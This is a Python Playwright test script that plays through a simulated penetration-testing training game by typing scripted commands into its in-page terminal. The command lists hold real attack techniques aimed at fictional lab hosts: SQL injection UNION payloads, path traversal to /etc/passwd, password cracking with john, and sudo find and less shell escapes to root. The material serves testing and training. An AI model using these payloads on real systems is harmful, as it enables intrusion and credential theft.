"""Plays all nine contracts through the real page, typing only what the hints teach. Needs: pip install playwright"""
import pathlib, sys, http.server, threading, functools
from playwright.sync_api import sync_playwright
root = pathlib.Path(__file__).resolve().parent.parent
shots = pathlib.Path(sys.argv[1]) if len(sys.argv) > 1 else None
class Q(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass
srv = http.server.ThreadingHTTPServer(('127.0.0.1', 0), functools.partial(Q, directory=str(root)))
threading.Thread(target=srv.serve_forever, daemon=True).start()
A = 'http://'
W = '--wordlist=/usr/share/wordlists/passwords.txt'
RUNS = {
 'c0': ['ls', 'cat welcome.txt', 'ls -a', 'cat .clearance', 'grep NOTE training/door.log', 'submit LANTERN-7734', 'submit ' + '15'],
 'c1': ['scope', 'nmap -sV 10.20.1.5', 'ftp 10.20.1.5', 'anonymous', '', 'ls', 'get patrons_export.csv', 'bye', 'cat patrons_export.csv'],
 'c2': ['curl http://10.31.4.20/robots.txt', 'gobuster dir -u http://10.31.4.20 -w /usr/share/wordlists/web-common.txt', 'curl http://10.31.4.20/backup/', 'curl http://10.31.4.20/backup/site-config.php.bak', 'ssh deploy@10.31.4.20', 'Rye-Starter-88', 'id', 'exit'],
 'c3': ['cat ~/work/finch/hashes.txt', 'hashid @finch', f'john {W} ~/work/finch/hashes.txt', f'john {W} --rules ~/work/finch/hashes.txt', 'john --show ~/work/finch/hashes.txt', 'submit ivers'],
 'c4': ['''curl "http://10.44.0.12/product?id=1'"''', 'curl "http://10.44.0.12/product?id=1+ORDER+BY+4"', 'curl "http://10.44.0.12/product?id=0+UNION+SELECT+table_name,2,3+FROM+information_schema.tables"', 'curl "http://10.44.0.12/product?id=0+UNION+SELECT+username,password,3+FROM+staff"', 'echo "admin:@vinyl2026" > ~/work/shop.txt', f'john {W} --rules ~/work/shop.txt', 'curl -d "username=admin&password=vinyl2026" http://10.44.0.12/admin'],
 'c5': ['curl -i -d "username=tester&password=parcel-test" http://10.52.8.30/login', 'curl -b "session=tst-7f3a91c2" http://10.52.8.30/api/invoices/1042', 'curl -b "session=tst-7f3a91c2" http://10.52.8.30/api/invoices/1041', 'curl -b "session=tst-7f3a91c2" "http://10.52.8.30/download?file=../../../etc/passwd"'],
 'c6': ['ssh student@10.60.2.7', 'foxglove-lab', 'cat /root/proof.txt', 'sudo -l', 'find / -type f -perm -o+w 2>/dev/null', 'sudo find . -exec /bin/sh \\; -quit', 'cat /root/proof.txt', 'submit FOXGLOVE-ROOT-5519', 'cat /etc/crontab', 'ls -l /opt/backup', 'submit /opt/backup/nightly.sh'],
 'c7': ['ssh analyst@10.70.3.11', 'night-shift', r'grep Failed /var/log/auth.log | grep -oE "[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+" | sort | uniq -c | sort -rn', 'submit 203.0.113.77', 'grep Accepted /var/log/auth.log | grep 203.0.113.77', 'submit ticketing', 'grep sudo /var/log/auth.log', 'submit /etc/cron.d/sysupdate', "grep echo /etc/cron.d/sysupdate | awk '{print $8}' | base64 -d", 'submit cdn.copper1ine-updates.example'],
 'c8': ['nmap -p- -T2 10.80.1.10', 'gobuster dir -u http://10.80.1.10:18080 -w /usr/share/wordlists/web-common.txt -t 3', 'curl http://10.80.1.10:18080/tools/', 'curl -o key http://10.80.1.10:18080/tools/deploy_key', 'ssh -i key deploy@10.80.1.10', 'chmod 600 key', 'ssh -i key deploy@10.80.1.10', 'cat /etc/hosts', 'nc -zv 172.16.9.25 80', 'curl http://172.16.9.25/', 'curl http://172.16.9.25/export/accounts.sql', 'exit', 'echo "svc_yard:@Forklift2025!" > y.txt', f'john {W} --rules y.txt', 'ssh -i key deploy@10.80.1.10', 'ssh svc_yard@172.16.9.25', 'Forklift2025!', 'sudo -l', 'sudo less /var/log/yard.log', '!sh', 'cat /root/proof.txt', 'submit HALCYON-ROOT-0098'],
}
import re, hashlib
fail = []
with sync_playwright() as p:
    b = p.chromium.launch(); pg = b.new_page(viewport={'width': 1440, 'height': 860})
    pg.on('pageerror', lambda e: fail.append('page error: ' + str(e)))
    pg.goto(f'http://127.0.0.1:{srv.server_port}/'); snap = lambda n: shots and pg.screenshot(path=str(shots / f'{n}.png'))
    pg.wait_for_timeout(500); snap('title'); pg.fill('#handle', 'Ian'); pg.click('#enter'); pg.wait_for_function("HZ.G.cur&&HZ.G.cur.id==='c0'&&!HZ.busy"); snap('c0-start')
    pg.evaluate('HZ.G.speed=0.02')
    for cid, cmds in RUNS.items():
        if cid != 'c0': pg.evaluate(f"HZ.take('{cid}')")
        for c in cmds:
            c = re.sub(r'@(finch|vinyl2026|Forklift2025!)(?=$|")', lambda m: hashlib.md5(m[1].encode()).hexdigest(), c)
            pg.fill('#cmd', c); pg.press('#cmd', 'Enter'); pg.wait_for_function('!HZ.busy||HZ.asking', timeout=20000)
        st = pg.evaluate('({o:HZ.G.objs,p:Math.round(HZ.G.peak),t:document.getElementById("log").innerText})'); snap(cid)
        print(cid, st['o'], 'peak risk', st['p']);
        if not all(st['o']): fail.append(cid + ' unfinished'); print(st['t'][-2500:])
        pg.click('#dock [data-win=report]'); n = pg.locator('#rep fieldset').count()
        for i in range(n): pg.check(f'input[name=q{i}][value="0"]')
        if cid == 'c1': snap('report')
        pg.click('#rep button'); snap(cid + '-paid'); print('   grade', pg.inner_text('.grade strong'), pg.inner_text('.bill').replace('\n', ' | '))
    # a reload keeps progress
    pg.evaluate("HZ.take('c1')"); pg.fill('#cmd', 'scope'); pg.press('#cmd', 'Enter'); pg.fill('#cmd', 'nmap 10.20.1.9'); pg.press('#cmd', 'Enter'); pg.wait_for_timeout(200)
    if 'out of scope' not in pg.inner_text('#log'): fail.append('scope guard')
    pg.reload(); pg.click('#enter'); pg.wait_for_function("HZ.G.cur&&!HZ.busy")
    if pg.evaluate("[HZ.S.money>0,HZ.G.objs[0],Object.keys(HZ.S.done).length]") != [True, True, 9]: fail.append('save did not restore')
    for n, w, h in (('pane', 720, 860), ('phone', 390, 800)):
        pg.set_viewport_size({'width': w, 'height': h}); pg.wait_for_timeout(300); snap(n)
        if pg.evaluate('document.documentElement.scrollWidth>innerWidth'): fail.append(n + ' overflows')
        for t in ('job', 'side'): pg.click(f'#dock [data-tab={t}]'); pg.wait_for_timeout(200); snap(f'{n}-{t}')
        pg.click('#dock [data-tab=term]')
    pg.click('#dock [data-win=jobs]'); snap('phone-jobs'); pg.click('#winx')
    pg.evaluate("localStorage.clear()"); pg.close(); pg = b.new_page(viewport={'width': 390, 'height': 800}); pg.goto(f'http://127.0.0.1:{srv.server_port}/'); pg.wait_for_timeout(400); snap('phone-title')
    b.close()
print('FAILED: ' + '; '.join(fail) if fail else 'ALL PASSED'); sys.exit(bool(fail))
